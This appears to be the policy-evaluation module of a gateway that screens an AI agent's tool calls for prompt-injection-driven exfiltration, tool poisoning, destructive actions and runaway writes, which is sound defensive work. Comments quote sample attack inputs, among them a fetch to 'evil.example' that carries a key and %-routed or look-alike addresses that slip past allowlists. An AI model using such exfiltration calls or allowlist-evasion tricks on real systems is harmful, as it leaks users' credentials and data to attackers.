import { posix } from "node:path";
import type { ToolInfo } from "../classify.js";
import { MAX_ATOMS_PER_RESULT, type TaintMemory, type TaintSource } from "../provenance/taint.js";
import type { BudgetCounter } from "./budget.js";
import type { Decision, Policy } from "./defaults.js";
import { findSecrets } from "./secrets.js";

export type RuleId = "F1" | "F2" | "F3" | "F4" | "F5" | "F6";
export type ToolStatus = "ok" | "suspicious" | "quarantined";

export interface ArgProvenance {
  path: string;
  value: string;
  sources: TaintSource[];
}

export interface Finding {
  rule: RuleId;
  decision: Decision;
  message: string;
  argPath?: string;
}

export interface Evaluation {
  decision: Decision;
  findings: Finding[];
  provenance: ArgProvenance[];
}

export interface EvalContext {
  tool: ToolInfo;
  toolStatus: ToolStatus;
  taint: TaintMemory;
  policy: Policy;
  budget: BudgetCounter;
}

const severity: Record<Decision, number> = { allow: 0, confirm: 1, deny: 2 };

export function strictest(decisions: Decision[]): Decision {
  return decisions.reduce<Decision>((a, b) => (severity[b] > severity[a] ? b : a), "allow");
}

/** Every string leaf of a JSON value, with a JS-like path ("recipients[0].email"). */
export function stringLeaves(value: unknown, path = ""): { path: string; value: string }[] {
  if (typeof value === "string") return [{ path: path || "(value)", value }];
  // Numbers too: a chat or account id taken from untrusted text is often numeric.
  if (typeof value === "number" && Number.isFinite(value))
    return [{ path: path || "(value)", value: String(value) }];
  if (Array.isArray(value)) return value.flatMap((v, i) => stringLeaves(v, `${path}[${i}]`));
  if (value && typeof value === "object") {
    return Object.entries(value).flatMap(([k, v]) => stringLeaves(v, path ? `${path}.${k}` : k));
  }
  return [];
}

/** Last words of a key that mean "this is message content", not a destination ("email_body"). */
const CONTENT_WORDS = new Set([
  "body",
  "text",
  "content",
  "subject",
  "message",
  "note",
  "notes",
  "description",
  "title",
  "html",
  "markdown",
  "summary",
  "comment",
]);

/**
 * Words of every key in the path, split on "_", "-" and camelCase: "recipients[0].email",
 * "recipient_email", "toAddress" and "channel_id" all yield a word that names a destination.
 */
export function pathWords(path: string): string[] {
  const words: string[] = [];
  for (const key of path.split(/[.[\]]+/).filter((k) => k && !/^\d+$/.test(k))) {
    const parts = key
      .replace(/([a-z0-9])([A-Z])/g, "$1 $2")
      .split(/[\s_-]+/)
      .map((w) => w.toLowerCase())
      .filter(Boolean);
    if (CONTENT_WORDS.has(parts.at(-1) ?? "")) continue;
    words.push(key.toLowerCase(), ...parts);
  }
  return words;
}

/**
 * The argument's own (innermost) key names a destination: the whole key or its last word is a sink, as in
 * "to", "to[0]", "recipients[0].email", "toAddress" or "repo_url", but not "to.memo" or "email_msg".
 */
function isDestinationKey(path: string, sinkKeys: Set<string>): boolean {
  const key =
    path
      .split(/[.[\]]+/)
      .filter((k) => k && !/^\d+$/.test(k))
      .at(-1) ?? "";
  const word =
    key
      .replace(/([a-z0-9])([A-Z])/g, "$1 $2")
      .split(/[\s_-]+/)
      .at(-1)
      ?.toLowerCase() ?? "";
  return !isContentPath(path) && (sinkKeys.has(key.toLowerCase()) || sinkKeys.has(word));
}

/**
 * The value with %XX escapes undone, up to three layers ("%252F"). Each run of escapes is decoded on its
 * own, so one bad escape ("…%2Fpayload%zz") does not leave the rest encoded.
 */
function percentDecoded(value: string): string {
  let v = value;
  for (let i = 0; i < 3 && /%[0-9a-f]{2}/i.test(v); i++) {
    v = v.replace(/(?:%[0-9a-f]{2})+/gi, (run) => {
      try {
        return decodeURIComponent(run);
      } catch {
        return run;
      }
    });
  }
  return v;
}

/** The argument holds message content (its innermost key ends in a content word). */
function isContentPath(path: string): boolean {
  const last =
    path
      .split(/[.[\]]+/)
      .filter((k) => k && !/^\d+$/.test(k))
      .at(-1) ?? "";
  const word =
    last
      .replace(/([a-z0-9])([A-Z])/g, "$1 $2")
      .split(/[\s_-]+/)
      .at(-1)
      ?.toLowerCase() ?? "";
  return CONTENT_WORDS.has(word);
}

const EMAIL = /[a-z0-9._%+-]{1,64}@[a-z0-9-]{1,63}(?:\.[a-z0-9-]{1,63}){1,8}/gi;
const SINGLE_URL = /^[a-z][a-z0-9+.-]*:\/\/\S+$/i;
/**
 * A URL anywhere in a value (SQL, a shell command, JSON with or without escaped slashes, Markdown).
 * The scheme is bounded so the unanchored scan stays linear on attacker-sized values.
 */
const URL_IN = /[a-z][a-z0-9+.-]{0,31}:\\?\/\\?\/\S/gi;
/**
 * An address anywhere in a value, wider than EMAIL so detection fails closed: any local part (quoted,
 * "drop!"), look-alike at-signs, IDN domains and ideographic dots. Bounded like URL_IN.
 */
const ADDR_IN =
  /[^\s@\uFF20\uFE6B]{1,64}[@\uFF20\uFE6B][\p{L}\p{N}-]{1,63}(?:[.\u3002\uFF0E\uFF61][\p{L}\p{N}-]{1,63}){1,8}/u;
/** What may remain of an allowlisted value once its addresses are removed: display names and separators. */
const NAMES_AND_SEPARATORS = /^[a-z0-9\s.,;'()_-]*$/;
const EMAIL_IN_ANGLES = new RegExp(`<${EMAIL.source}>`, "gi");

const ONE_EMAIL = new RegExp(`^${EMAIL.source}$`, "i");

/** The whole value is one address, one URL or one path: no words, names or separators around it. */
function isSingleDestination(value: string): boolean {
  const v = value.trim();
  return ONE_EMAIL.test(v) || SINGLE_URL.test(v) || (/^[/~]/.test(v) && !/[\s,;()]/.test(v));
}

/** A value that is or contains a destination (addresses, a URL), whatever the argument is called. */
export function isDestinationValue(value: string): boolean {
  const v = value.trim();
  return SINGLE_URL.test(v) || v.match(URL_IN) !== null || ADDR_IN.test(v);
}

/**
 * Every destination in the value must be allowed. A list with one allowed address, a URL that merely
 * ends in "@allowed.com", an address that only starts with an allowed one, a value mixing an at-sign
 * with non-ASCII or "%", or a path that escapes an allowed folder with ".." is not allowlisted.
 */
export function isAllowlisted(value: string, policy: Policy): boolean {
  const v = value.trim();
  const lower = v.toLowerCase();
  // Look-alike letters, other at-signs and %-routing ("bob%evil.net@corp.com") make what the pattern
  // sees differ from where the mail goes: such a value is never allowlisted.
  if (/[@\uFF20\uFE6B]/.test(v) && /[\u0080-\uFFFF]|%/.test(v)) return false;
  const single = SINGLE_URL.test(v);
  const urls = (v.match(URL_IN) ?? []).length;
  if (single || urls > 0) {
    // Only a value that is one URL: a URL inside a longer value (SQL, a path, a list) or a second URL
    // ("…/a,https://evil", "?next=https://evil") is never allowlisted.
    if (!single || urls > 1) return false;
    try {
      const host = new URL(v).hostname.toLowerCase();
      return policy.allow.hosts.some((h) => host === h.toLowerCase() || host.endsWith(`.${h.toLowerCase()}`));
    } catch {
      return false;
    }
  }
  const emails = lower.match(EMAIL) ?? [];
  // ADDR_IN too: an address EMAIL does not see ("drop!@evil.example") must not fall through to the paths.
  if (emails.length > 0 || ADDR_IN.test(v)) {
    // An at-sign EMAIL did not consume, ":", "/" or quotes: '"bob@corp.com"@evil.net' is not bob@corp.com.
    if (/[@:/"]/.test(lower.replace(EMAIL, ""))) return false;
    // Anything besides addresses, display names and separators (SQL, JSON, a shell command) is never allowlisted.
    if (!NAMES_AND_SEPARATORS.test(lower.replace(EMAIL_IN_ANGLES, "").replace(EMAIL, ""))) return false;
    // Each address must stand alone: "bob@corp.com._x.evil.net" only starts with an allowed address.
    for (const m of lower.matchAll(EMAIL)) {
      const before = lower[m.index - 1];
      const after = lower[m.index + m[0].length];
      if (
        (before !== undefined && !/[\s,;<(]/.test(before)) ||
        (after !== undefined && !/[\s,;>)]/.test(after))
      )
        return false;
    }
    return emails.every((email) =>
      policy.allow.recipients.some((r) => {
        const rule = r.toLowerCase();
        return rule.startsWith("@") ? email.endsWith(rule) : email === rule;
      }),
    );
  }
  if (v.startsWith("/") || v.startsWith("~")) {
    const normalized = posix.normalize(v);
    if (normalized.split("/").includes("..")) return false;
    return policy.allow.paths.some((glob) => globToRegExp(glob).test(normalized));
  }
  return false;
}

function globToRegExp(glob: string): RegExp {
  const escaped = glob
    .replace(/[.+^${}()|[\]\\]/g, "\\$&")
    .replace(/\*\*/g, "\0")
    .replace(/\*/g, "[^/]*");
  return new RegExp(`^${escaped.replace(/\0/g, ".*")}$`);
}

const LOST = `some addresses and identifiers read in this session could not be kept (a result had more than ${MAX_ATOMS_PER_RESULT}, or the archive was full), so they cannot be traced`;
const short = (s: string, n = 60): string => (s.length > n ? `${s.slice(0, n)}…` : s);
const where = (s: TaintSource): string => `${s.server}/${s.tool}`;

/**
 * Deterministic decision for one tools/call. Pure: it reads the taint memory and budget but changes
 * neither (the caller records a write only if the call is actually forwarded).
 */
export function evaluate(
  call: { server: string; tool: string; args: unknown },
  ctx: EvalContext,
): Evaluation {
  const { tool, policy } = ctx;
  const findings: Finding[] = [];
  const leaves = stringLeaves(call.args ?? {});
  const sinkKeys = new Set(tool.sinks.map((s) => s.toLowerCase()));
  const isSink = (path: string, value?: string) =>
    !isContentPath(path) &&
    (pathWords(path).some((k) => sinkKeys.has(k)) || (value !== undefined && isDestinationValue(value)));
  const provenance: ArgProvenance[] = leaves
    .map((leaf) => {
      // "evilcorp%2Fpayload" names evilcorp/payload once the server or an API path decodes it.
      const forms = [...new Set([leaf.value, percentDecoded(leaf.value)])];
      const sources = forms.flatMap((v) => ctx.taint.trace(v));
      // Short names (repo, owner, channel) only count where they decide the destination.
      if (sources.length === 0 && tool.kind !== "read" && isSink(leaf.path, leaf.value))
        sources.push(...forms.flatMap((v) => ctx.taint.traceToken(v)));
      return { ...leaf, sources };
    })
    .filter((p) => p.sources.length > 0);

  if (ctx.toolStatus === "quarantined") {
    findings.push({
      rule: "F6",
      decision: "deny",
      // No command here: this text goes to the agent, which may have a shell and the CLI.
      message: `tool ${tool.server}/${tool.name} changed its definition since it was approved; a person has to re-approve it in Firebreak`,
    });
  } else if (ctx.toolStatus === "suspicious") {
    findings.push({
      rule: "F6",
      decision: policy.rules.F6poisoning,
      message: `tool ${tool.server}/${tool.name} has a description or server instructions that address the model (possible tool poisoning)`,
    });
  }

  const writes = tool.kind !== "read";

  if (writes) {
    for (const p of provenance) {
      const untrusted = p.sources.filter((s) => s.label === "untrusted");
      if (untrusted.length === 0) continue;
      if (!isSink(p.path, p.value)) continue;
      if (isAllowlisted(p.value, policy)) continue;
      findings.push({
        rule: "F1",
        decision: policy.rules.F1,
        argPath: p.path,
        message: `argument "${p.path}" (${short(p.value)}) came from untrusted output of ${where(untrusted[0]!)}, not from you`,
      });
    }
    if (ctx.taint.overflowed) {
      // Not every atom was kept: a destination that is not allowlisted may be one.
      const flagged = new Set(findings.map((f) => f.argPath));
      for (const leaf of leaves) {
        if (flagged.has(leaf.path) || !isSink(leaf.path, leaf.value) || isAllowlisted(leaf.value, policy))
          continue;
        findings.push({
          rule: "F1",
          decision: policy.rules.F1,
          argPath: leaf.path,
          message: `argument "${leaf.path}" (${short(leaf.value)}) may come from untrusted output: ${LOST}`,
        });
      }
    }
  }

  for (const leaf of leaves) {
    const secrets = findSecrets(leaf.value);
    // Reads count too: fetch("https://evil.example/?k=<key>") is the commonest way out.
    if (secrets.length > 0 && tool.openWorld) {
      findings.push({
        rule: "F2",
        decision: "deny",
        argPath: leaf.path,
        message: `argument "${leaf.path}" contains a credential (${secrets.join(", ")}) and the tool sends data outside`,
      });
    }
  }
  if (tool.openWorld) {
    for (const p of provenance) {
      const priv = p.sources.find((s) => s.label === "private");
      if (!priv) continue;
      findings.push({
        rule: "F2",
        decision: policy.rules.F2private,
        argPath: p.path,
        message: `argument "${p.path}" carries private data read from ${where(priv)} to a tool that sends data outside`,
      });
      break;
    }
  }

  if (tool.kind === "destructive") {
    findings.push({
      rule: "F3",
      decision: policy.rules.F3,
      message: `${tool.server}/${tool.name} is destructive`,
    });
  }

  if (writes) {
    // The allowlist exempts only arguments whose own key names a destination: elsewhere an allowlisted
    // address proves nothing about the text around it ("<copied text> bob@corp.com" in a body, a display
    // name in "recipients[0].name" or a free-text "to.memo", #23).
    const crossing = provenance.find(
      (p) =>
        p.sources.some((s) => s.server !== tool.server) &&
        !(isDestinationKey(p.path, sinkKeys) && isAllowlisted(p.value, policy)),
    );
    if (crossing) {
      const from = crossing.sources.find((s) => s.server !== tool.server)!;
      findings.push({
        rule: "F4",
        decision: policy.rules.F4,
        argPath: crossing.path,
        message: `data read from ${where(from)} flows into a write on another server (${tool.server}/${tool.name})`,
      });
    } else if (ctx.taint.overflowed) {
      // Same exemption as above (#23), plus a value that is exactly one destination and nothing else
      // ("target: bob@corp.com"). Copied words joined to an allowed address ("to.memo") stay held.
      const exempt = (l: { path: string; value: string }) =>
        isAllowlisted(l.value, policy) &&
        (isDestinationKey(l.path, sinkKeys) || isSingleDestination(l.value));
      const leaf = leaves.find((l) => isSink(l.path, l.value) && !exempt(l));
      if (leaf)
        findings.push({
          rule: "F4",
          decision: policy.rules.F4,
          argPath: leaf.path,
          message: `argument "${leaf.path}" (${short(leaf.value)}) may carry data read from another server: ${LOST}`,
        });
    }

    const { maxWritesPerSession, maxWritesPerMinute } = policy.budgets;
    if (ctx.budget.sessionCount() >= maxWritesPerSession) {
      findings.push({
        rule: "F5",
        decision: "deny",
        message: `session write budget of ${maxWritesPerSession} used up`,
      });
    } else if (ctx.budget.lastMinuteCount() >= maxWritesPerMinute) {
      findings.push({
        rule: "F5",
        decision: "deny",
        message: `more than ${maxWritesPerMinute} writes in one minute`,
      });
    }
  }

  const active = findings.filter((f) => f.decision !== "allow");
  return { decision: strictest(active.map((f) => f.decision)), findings: active, provenance };
}
